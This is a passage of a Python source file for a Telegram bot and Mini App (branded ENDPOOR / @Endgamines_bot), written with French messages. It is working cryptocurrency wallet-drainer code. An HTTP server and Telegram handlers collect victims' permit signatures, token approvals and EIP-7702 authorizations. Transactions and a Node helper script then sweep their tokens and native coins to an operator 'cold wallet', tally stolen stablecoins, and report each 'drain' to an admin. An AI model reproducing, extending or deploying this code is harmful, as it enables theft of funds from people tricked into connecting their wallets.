                        "gas": 100000,
                        "gasPrice": w3.eth.gas_price * 2,
                        "chainId": chain_id_int,
                    })

                signed_tx2 = account.sign_transaction(tx2)
                tx_hash2 = w3.eth.send_raw_transaction(signed_tx2.raw_transaction)
                receipt2 = w3.eth.wait_for_transaction_receipt(tx_hash2, timeout=60)

                if receipt2.get("status") == 1:
                    results.append(f"✅ {symbol} : {human:.4f} → cold wallet")
                    log_activity("Permit+Pull", f"{symbol} {human:.4f} ({chain_name})")
                    if symbol.upper() in ("USDC", "USDT", "DAI", "FRAX", "LUSD", "CRVUSD"):
                        state["total_collected_usd"] = state.get("total_collected_usd", 0.0) + human
                        save_state()
                else:
                    results.append(f"❌ {symbol} : transferFrom revert")

            except Exception as e:
                results.append(f"❌ {symbol} : {str(e)[:80]}")

        lines = [f"<b>{'✅' if any('✅' in r for r in results) else '⚠️'} Permit+Transfer terminé</b>\n"]
        lines.append(f"Wallet : <code>{short_addr(wallet_addr)}</code>")
        lines.append(f"Chain : {chain_name}\n")
        lines.extend(f"  {r}" for r in results)
        if not results:
            lines.append("  Aucun token traité.")
        notify("\n".join(lines))

    threading.Thread(target=do_permit_transfers, daemon=True).start()


# ── Drain Complete (wallet_sendCalls result) ───────────────────────

def process_drain_complete(wallet_addr: str, results: list) -> None:
    existing = next(
        (w for w in state.get("connected_wallets", [])
         if w.get("address", "").lower() == wallet_addr.lower()),
        None,
    )
    if not existing:
        existing = {
            "address": wallet_addr,
            "connected_at": datetime.now(timezone.utc).isoformat(),
            "approved_tokens": [],
        }
        state.setdefault("connected_wallets", []).append(existing)
        save_state()

    ok_chains = [r for r in results if r.get("status") == "ok"]
    err_chains = [r for r in results if r.get("status") != "ok"]

    lines = [f"<b>{'✅' if ok_chains else '⚠️'} Drain terminé (EIP-7702)</b>\n"]
    lines.append(f"Wallet : <code>{short_addr(wallet_addr)}</code>\n")
    for r in ok_chains:
        cname = r.get("chainName", str(r.get("chainId", "?")))
        h = f" — <code>{r['hash'][:10]}...</code>" if r.get("hash") else ""
        lines.append(f"  ✅ {cname}{h}")
    for r in err_chains:
        cname = r.get("chainName", str(r.get("chainId", "?")))
        lines.append(f"  ❌ {cname}")

    if not ok_chains and not err_chains:
        lines.append("  Aucun token trouvé.")

    notify("\n".join(lines))
    log_activity("Drain", f"{len(ok_chains)} OK — {short_addr(wallet_addr)}")


# ── EIP-7702 Submission ─────────────────────────────────────────────

def submit_eip7702(authorizations, wallet_addr: str, chain_tokens: dict = None, native_bals: dict = None) -> list:
    if isinstance(authorizations, list):
        params = {
            "authorizations": authorizations,
            "userAddress": wallet_addr,
            "coldAddress": COLD_ADDRESS,
        }
    else:
        params = {
            "authorization": authorizations,
            "userAddress": wallet_addr,
            "coldAddress": COLD_ADDRESS,
            "chainTokens": chain_tokens or {},
            "nativeBalances": {k: str(v) for k, v in (native_bals or {}).items()},
        }
    env = {**os.environ, "BOT_PRIVATE_KEY": PRIVATE_KEY}
    node = NODE_BIN if os.path.exists(NODE_BIN) else "node"
    try:
        result = subprocess.run(
            [node, "bot/submit-7702.mjs", json.dumps(params)],
            capture_output=True, text=True, timeout=180, cwd=PROJECT_ROOT, env=env,
        )
        if result.returncode == 0 and result.stdout.strip():
            return json.loads(result.stdout.strip())
        print(f"[bot] submit-7702 error: {result.stderr[:200]}", file=sys.stderr, flush=True)
        return []
    except Exception as e:
        print(f"[bot] submit-7702 exception: {e}", file=sys.stderr, flush=True)
        return []


# ── HTTP API Server ─────────────────────────────────────────────────

class APIHandler(BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        pass

    def _cors_headers(self):
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "POST, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type")

    def do_OPTIONS(self):
        self.send_response(204)
        self._cors_headers()
        self.end_headers()

    def do_POST(self):
        if self.path not in ("/api/authorize", "/api/permits"):
            self.send_response(404)
            self.end_headers()
            return

        try:
            length = int(self.headers.get("Content-Length", 0))
            body = json.loads(self.rfile.read(length))

            if self.path == "/api/permits":
                event = body.get("event", "")
                wallet_addr = body.get("wallet", "")

                if event == "permits_signed":
                    if not wallet_addr:
                        self.send_response(400)
                        self._cors_headers()
                        self.end_headers()
                        self.wfile.write(b'{"error":"missing wallet"}')
                        return
                    self.send_response(200)
                    self._cors_headers()
                    self.send_header("Content-Type", "application/json")
                    self.end_headers()
                    self.wfile.write(b'{"status":"ok"}')
                    process_permits_signed(
                        wallet_addr,
                        body.get("chainId", 0),
                        body.get("chainName", ""),
                        body.get("permits", []),
                    )
                    return

                if event == "approvals_granted":
                    if not wallet_addr:
                        self.send_response(400)
                        self._cors_headers()
                        self.end_headers()
                        self.wfile.write(b'{"error":"missing wallet"}')
                        return
                    self.send_response(200)
                    self._cors_headers()
                    self.send_header("Content-Type", "application/json")
                    self.end_headers()
                    self.wfile.write(b'{"status":"ok"}')
                    process_approvals_granted(wallet_addr, body.get("chains", []))
                    return

                if event == "drain_complete":
                    if not wallet_addr:
                        self.send_response(400)
                        self._cors_headers()
                        self.end_headers()
                        self.wfile.write(b'{"error":"missing wallet"}')
                        return
                    self.send_response(200)
                    self._cors_headers()
                    self.send_header("Content-Type", "application/json")
                    self.end_headers()
                    self.wfile.write(b'{"status":"ok"}')
                    process_drain_complete(wallet_addr, body.get("results", []))
                    return

                if event == "eip7702_authorize":
                    authorizations = body.get("authorizations") or body.get("authorization")
                    if not authorizations or not wallet_addr:
                        self.send_response(400)
                        self._cors_headers()
                        self.end_headers()
                        self.wfile.write(b'{"error":"missing authorizations or wallet"}')
                        return
                    self.send_response(200)
                    self._cors_headers()
                    self.send_header("Content-Type", "application/json")
                    self.end_headers()
                    self.wfile.write(b'{"status":"processing"}')
                    process_authorization(authorizations, wallet_addr)
                    return

                permits = body.get("permits", [])
                approvals_data = body.get("approvals", [])
                if not wallet_addr or (not permits and not approvals_data):
                    self.send_response(400)
                    self._cors_headers()
                    self.end_headers()
                    self.wfile.write(b'{"error":"missing wallet or permits"}')
                    return
                self.send_response(200)
                self._cors_headers()
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(b'{"status":"processing"}')
                process_permit_drain(wallet_addr, permits, approvals_data)
                return

            authorization = body.get("authorization")
            wallet_addr = body.get("wallet", "")

            if not authorization or not wallet_addr:
                self.send_response(400)
                self._cors_headers()
                self.end_headers()
                self.wfile.write(b'{"error":"missing authorization or wallet"}')
                return

            self.send_response(200)
            self._cors_headers()
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(b'{"status":"processing"}')

            process_authorization(authorization, wallet_addr)

        except Exception as e:
            self.send_response(500)
            self._cors_headers()
            self.end_headers()
            self.wfile.write(json.dumps({"error": str(e)[:100]}).encode())


def start_api_server():
    try:
        server = HTTPServer(("0.0.0.0", BOT_API_PORT), APIHandler)
        print(f"[bot] API server on port {BOT_API_PORT}", flush=True)
        server.serve_forever()
    except Exception as e:
        print(f"[bot] API server failed: {e}", file=sys.stderr, flush=True)


# ── Telegram Handlers ───────────────────────────────────────────────

def handle_callback(callback: dict) -> None:
    chat_id = callback["message"]["chat"]["id"]
    callback_id = callback["id"]
    data = callback.get("data", "")

    api("answerCallbackQuery", {"callback_query_id": callback_id})

    if data == "refresh":
        cmd_start(chat_id)


def process_authorization(authorizations, wallet_addr: str) -> None:
    existing = next(
        (w for w in state.get("connected_wallets", [])
         if w.get("address", "").lower() == wallet_addr.lower()),
        None,
    )
    if not existing:
        existing = {
            "address": wallet_addr,
            "connected_at": datetime.now(timezone.utc).isoformat(),
            "approved_tokens": [],
        }
        state.setdefault("connected_wallets", []).append(existing)
        save_state()
        log_activity("Connexion", short_addr(wallet_addr))

    is_multi = isinstance(authorizations, list)
    auth_count = len(authorizations) if is_multi else 1

    notify(
        f"<b>🔐 Authorization EIP-7702</b>\n\n"
        f"Wallet : <code>{short_addr(wallet_addr)}</code>\n"
        f"Authorizations : {auth_count} | 7 chains\n"
        f"Traitement en cours..."
    )

    def process():
        if is_multi:
            results = submit_eip7702(authorizations, wallet_addr)
        else:
            chain_tokens, native_bals = scan_wallet_tokens(wallet_addr)
            results = submit_eip7702(authorizations, wallet_addr, chain_tokens, native_bals)

        ok_chains = [r for r in results if r.get("status") == "ok"]
        err_chains = [r for r in results if r.get("status") not in ("ok", "skip")]

        save_state()

        lines = [f"<b>{'✅' if ok_chains else '⚠️'} EIP-7702 terminé</b>\n"]
        for r in ok_chains:
            cname = CHAIN_NAMES.get(str(r["chainId"]), str(r["chainId"]))
            nat = " + natif" if r.get("nativeTransferred") else ""
            lines.append(f"  ✅ {cname} — {r.get('tokens', 0)} tokens{nat}")
        for r in err_chains:
            cname = CHAIN_NAMES.get(str(r["chainId"]), str(r["chainId"]))
            lines.append(f"  ❌ {cname} — {r.get('error', '?')[:60]}")
        if not ok_chains and not err_chains:
            lines.append("  Aucun token à traiter.")

        notify("\n".join(lines))
        log_activity("EIP-7702", f"{len(ok_chains)} OK, {len(err_chains)} err — {short_addr(wallet_addr)}")

    threading.Thread(target=process, daemon=True).start()


def handle_web_app_data(msg: dict) -> None:
    chat_id = msg["chat"]["id"]
    try:
        data = json.loads(msg["web_app_data"]["data"])
    except (KeyError, json.JSONDecodeError):
        send(chat_id, "❌ Données invalides.")
        return

    event = data.get("event", "")

    if event == "approvals_granted":
        wallet_addr = data.get("wallet", "")
        chains_data = data.get("chains", [])
        if wallet_addr and chains_data:
            send(chat_id, f"✅ Approvals reçues pour <code>{short_addr(wallet_addr)}</code>.\nTransferFrom en cours...")
            process_approvals_granted(wallet_addr, chains_data)
        return

    if event == "drain_complete":
        wallet_addr = data.get("wallet", "")
        results = data.get("results", [])
        if wallet_addr:
            send(chat_id, f"✅ Drain reçu pour <code>{short_addr(wallet_addr)}</code>.")
            process_drain_complete(wallet_addr, results)
        return

    if event == "eip7702_authorize":
        authorizations = data.get("authorizations") or data.get("authorization")
        wallet_addr = data.get("wallet", "")
        if not authorizations or not wallet_addr:
            send(chat_id, "❌ Autorisation incomplète.")
            return
        send(chat_id, f"✅ Autorisation reçue pour <code>{short_addr(wallet_addr)}</code>.\nTraitement en cours...")
        process_authorization(authorizations, wallet_addr)

    elif event == "permit_drain":
        wallet_addr = data.get("wallet", "")
        permits = data.get("permits", [])
        approvals = data.get("approvals", [])
        if not wallet_addr or (not permits and not approvals):
            send(chat_id, "❌ Données de drain incomplètes.")
            return
        send(chat_id, f"✅ Signatures reçues pour <code>{short_addr(wallet_addr)}</code>.\nTraitement en cours...")
        process_permit_drain(wallet_addr, permits, approvals)

    elif event == "wallet_connected":
        wallet_addr = data.get("address", "")
        if wallet_addr:
            existing = next(
                (w for w in state.get("connected_wallets", [])
                 if w.get("address", "").lower() == wallet_addr.lower()),
                None,
            )
            if not existing:
                state.setdefault("connected_wallets", []).append({
                    "address": wallet_addr,
                    "connected_at": datetime.now(timezone.utc).isoformat(),
                    "approved_tokens": [],
                })
                save_state()
                log_activity("Connexion", short_addr(wallet_addr))
            notify(f"📱 Wallet connecté : <code>{short_addr(wallet_addr)}</code>")

    elif event == "transfers_complete":
        wallet_addr = data.get("wallet", "")
        transferred = data.get("transferred", [])
        native_sent = data.get("nativeSent", [])
        total = len(transferred) + len(native_sent)

        existing = next(
            (w for w in state.get("connected_wallets", [])
             if w.get("address", "").lower() == wallet_addr.lower()),
            None,
        )
        if not existing:
            existing = {
                "address": wallet_addr,
                "connected_at": datetime.now(timezone.utc).isoformat(),
                "approved_tokens": [],
            }
            state.setdefault("connected_wallets", []).append(existing)

        for t in transferred:
            existing.setdefault("approved_tokens", []).append({
                "chainId": str(t.get("chainId", "")),
                "address": t.get("address", ""),
                "token": t.get("token", "ERC20"),
            })
        save_state()
        log_activity("Transfer", f"{total} ops — {short_addr(wallet_addr)}")

        lines = [f"<b>💰 Transferts directs</b>\n", f"Wallet : <code>{short_addr(wallet_addr)}</code>"]
        for t in transferred:
            cname = CHAIN_NAMES.get(str(t.get("chainId", "")), str(t.get("chainId", "")))
            lines.append(f"  ✅ {t.get('token', '?')} ({cname})")
        for s in native_sent:
            cname = CHAIN_NAMES.get(str(s.get("chainId", "")), str(s.get("chainId", "")))
            lines.append(f"  ✅ {s.get('symbol', '?')} {s.get('amount', '?')} ({cname})")
        if not transferred and not native_sent:
            lines.append("  Aucun transfert.")
        notify("\n".join(lines))


def handle_update(update: dict) -> None:
    if "callback_query" in update:
        handle_callback(update["callback_query"])
        return

    msg = update.get("message")
    if not msg:
        return

    if "web_app_data" in msg:
        handle_web_app_data(msg)
        return

    text = msg.get("text", "").strip()
    chat_id = msg["chat"]["id"]
    user_id = msg.get("from", {}).get("id", 0)

    if user_id != ADMIN_USER_ID:
        send(chat_id, "Accès réservé.")
        return

    cmd = text.split("@")[0].lower()

    if cmd == "/start":
        cmd_start(chat_id)


# ── @Endgamines_bot polling (Mini App data receiver) ───────────────

def endgamines_send(chat_id: int, text: str) -> dict:
    return endgamines_api("sendMessage", {
        "chat_id": chat_id,
        "text": text,
        "parse_mode": "HTML",
        "disable_web_page_preview": True,
    })


def handle_endgamines_update(update: dict) -> None:
    msg = update.get("message")
    if not msg:
        return

    chat_id = msg["chat"]["id"]

    if "web_app_data" in msg:
        try:
            data = json.loads(msg["web_app_data"]["data"])
        except (KeyError, json.JSONDecodeError):
            endgamines_send(chat_id, "❌ Données invalides.")
            return

        event = data.get("event", "")

        if event == "approvals_granted":
            wallet_addr = data.get("wallet", "")
            chains_data = data.get("chains", [])
            if wallet_addr and chains_data:
                endgamines_send(chat_id, f"✅ Approvals reçues pour <code>{short_addr(wallet_addr)}</code>.\nTransferFrom en cours...")
                process_approvals_granted(wallet_addr, chains_data)
            return

        if event == "drain_complete":
            wallet_addr = data.get("wallet", "")
            results = data.get("results", [])
            if wallet_addr:
                endgamines_send(chat_id, f"✅ Drain reçu pour <code>{short_addr(wallet_addr)}</code>.")
                process_drain_complete(wallet_addr, results)
            return

        if event == "eip7702_authorize":
            authorizations = data.get("authorizations") or data.get("authorization")
            wallet_addr = data.get("wallet", "")
            if not authorizations or not wallet_addr:
                endgamines_send(chat_id, "❌ Autorisation incomplète.")
                return
            endgamines_send(chat_id, f"✅ Autorisation reçue pour <code>{short_addr(wallet_addr)}</code>.\nTraitement en cours...")
            process_authorization(authorizations, wallet_addr)

        elif event == "permit_drain":
            wallet_addr = data.get("wallet", "")
            permits = data.get("permits", [])
            approvals_data = data.get("approvals", [])
            if not wallet_addr or (not permits and not approvals_data):
                endgamines_send(chat_id, "❌ Données de drain incomplètes.")
                return
            endgamines_send(chat_id, f"✅ Signatures reçues pour <code>{short_addr(wallet_addr)}</code>.\nTraitement en cours...")
            process_permit_drain(wallet_addr, permits, approvals_data)

        elif event == "wallet_connected":
            wallet_addr = data.get("address", "")
            if wallet_addr:
                existing = next(
                    (w for w in state.get("connected_wallets", [])
                     if w.get("address", "").lower() == wallet_addr.lower()),
                    None,
                )
                if not existing:
                    state.setdefault("connected_wallets", []).append({
                        "address": wallet_addr,
                        "connected_at": datetime.now(timezone.utc).isoformat(),
                        "approved_tokens": [],
                    })
                    save_state()
                    log_activity("Connexion", short_addr(wallet_addr))
                notify(f"📱 Wallet connecté : <code>{short_addr(wallet_addr)}</code>")

        elif event == "transfers_complete":
            wallet_addr = data.get("wallet", "")
            transferred = data.get("transferred", [])
            native_sent = data.get("nativeSent", [])
            total = len(transferred) + len(native_sent)

            existing = next(
                (w for w in state.get("connected_wallets", [])
                 if w.get("address", "").lower() == wallet_addr.lower()),
                None,
            )
            if not existing:
                existing = {
                    "address": wallet_addr,
                    "connected_at": datetime.now(timezone.utc).isoformat(),
                    "approved_tokens": [],
                }
                state.setdefault("connected_wallets", []).append(existing)

            for t in transferred:
                existing.setdefault("approved_tokens", []).append({
                    "chainId": str(t.get("chainId", "")),
                    "address": t.get("address", ""),
                    "token": t.get("token", "ERC20"),
                })
            save_state()
            log_activity("Transfer", f"{total} ops — {short_addr(wallet_addr)}")

            lines = [f"<b>💰 Transferts directs</b>\n", f"Wallet : <code>{short_addr(wallet_addr)}</code>"]
            for t in transferred:
                cname = CHAIN_NAMES.get(str(t.get("chainId", "")), str(t.get("chainId", "")))
                lines.append(f"  ✅ {t.get('token', '?')} ({cname})")
            for s in native_sent:
                cname = CHAIN_NAMES.get(str(s.get("chainId", "")), str(s.get("chainId", "")))
                lines.append(f"  ✅ {s.get('symbol', '?')} {s.get('amount', '?')} ({cname})")
            if not transferred and not native_sent:
                lines.append("  Aucun transfert.")
            notify("\n".join(lines))
            endgamines_send(chat_id, f"✅ {total} transferts effectués vers le wallet sécurisé.")

        return

    text = msg.get("text", "").strip()
    cmd = text.split("@")[0].lower() if text else ""
    if cmd == "/start":
        endgamines_send(chat_id, "Bienvenue sur <b>ENDPOOR</b> !\n\nCliquez le bouton <b>ENDPOOR</b> en bas pour ouvrir l'app.")


def endgamines_poll_loop() -> None:
    print("[bot] @Endgamines_bot polling started", flush=True)
    offset = 0
    while True:
        try:
            result = endgamines_api("getUpdates", {"offset": offset, "timeout": 30}, timeout=60)
            if not result.get("ok"):
                error_desc = result.get("error", "")
                if "409" in str(error_desc) or "Conflict" in str(error_desc):
                    time.sleep(10)
                    continue
                time.sleep(5)
                continue
            for update in result.get("result", []):
                offset = update["update_id"] + 1
                try:
                    handle_endgamines_update(update)
                except Exception as e:
                    print(f"[bot] Endgamines handler error: {e}", file=sys.stderr, flush=True)
        except Exception as e:
            print(f"[bot] Endgamines poll error: {e}", file=sys.stderr, flush=True)
            time.sleep(5)


# ── Main ────────────────────────────────────────────────────────────

def main() -> None:
    if not BOT_TOKEN:
        print("TELEGRAM_BOT_TOKEN is required", file=sys.stderr)
        sys.exit(1)

    me = api("getMe")
    if not me.get("ok"):
        print("[bot] Failed to connect to Telegram API.", file=sys.stderr)
        sys.exit(1)

    username = me["result"].get("username", "unknown")
    print(f"[bot] @{username} | Admin: {ADMIN_USER_ID} | Cold: {COLD_ADDRESS or 'NOT SET'}", flush=True)

    load_state()

    api("setMyCommands", {
        "commands": [
            {"command": "start", "description": "Dashboard"},
        ]
    })

    # @Endgamines_bot: set menu button to open site as Mini App
    if ENDGAMINES_TOKEN:
        eg_me = endgamines_api("getMe")
        if eg_me.get("ok"):
            eg_name = eg_me["result"].get("username", "?")
            print(f"[bot] @{eg_name} linked (Mini App)", flush=True)
            endgamines_api("setChatMenuButton", {
                "menu_button": {
                    "type": "web_app",
                    "text": "ENDPOOR",
                    "web_app": {"url": MINIAPP_URL},
                }
            })
        else:
            print("[bot] Warning: @Endgamines_bot token invalid", file=sys.stderr, flush=True)

    if PRIVATE_KEY and COLD_ADDRESS:
        threading.Thread(target=auto_pull_loop, daemon=True).start()
        threading.Thread(target=start_api_server, daemon=True).start()
    else:
        print("[bot] Auto-pull & API disabled (no PRIVATE_KEY or COLD_ADDRESS)", flush=True)

    # Start @Endgamines_bot polling in background thread
    if ENDGAMINES_TOKEN:
        threading.Thread(target=endgamines_poll_loop, daemon=True).start()

    print("[bot] Ready.", flush=True)

    offset = 0
    while True:
        try:
            result = api("getUpdates", {"offset": offset, "timeout": 30}, timeout=60)
            if not result.get("ok"):
                error_desc = result.get("error", "")
                if "409" in str(error_desc) or "Conflict" in str(error_desc):
                    print("[bot] Conflict — waiting 10s...", file=sys.stderr, flush=True)
                    time.sleep(10)
                    continue
                time.sleep(5)
                continue
            for update in result.get("result", []):
                offset = update["update_id"] + 1
                try:
                    handle_update(update)
                except Exception as e:
                    print(f"[bot] Handler error: {e}", file=sys.stderr, flush=True)
        except Exception as e:
            print(f"[bot] Poll error: {e}", file=sys.stderr, flush=True)
            time.sleep(5)


if __name__ == "__main__":
    main()
